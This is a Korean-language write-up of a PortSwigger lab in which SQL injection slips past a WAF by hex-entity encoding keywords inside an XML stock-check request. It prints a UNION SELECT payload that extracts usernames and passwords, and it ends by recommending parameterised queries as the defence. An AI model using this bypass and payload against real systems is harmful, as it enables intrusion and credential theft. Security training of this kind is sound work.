# 필터 우회: XML 인코딩

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

WAF가 SQL 키워드를 차단할 때, XML 본문에서 **엔티티 인코딩**으로 필터를 우회해 데이터를 뽑는다.

## 정찰

재고 확인 기능이 XML 본문을 보낸다.

```xml
<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>
```

`productId` 에 SQL을 넣으면 WAF가 `UNION`, `SELECT` 등을 차단한다.

## 풀이

키워드를 HTML/XML 엔티티(예: 16진수 엔티티)로 인코딩하면 XML 파서는 디코딩하지만 WAF는 못 알아챈다. Burp의 **Hackvertor** `<@hex_entities>...<@/hex_entities>` 로 감싼다.

```xml
<productId><@hex_entities>1 UNION SELECT username || '~' || password FROM users<@/hex_entities></productId>
```

응답(재고 수 위치)에 자격 증명이 실려 나온다.

## 포인트

- 입력단 필터는 **디코딩 단계 차이**로 우회된다. 파서가 보는 값과 WAF가 보는 값이 다르다는 점이 핵심.
- 방어는 필터가 아니라 파라미터 바인딩이어야 하는 이유이기도 하다.
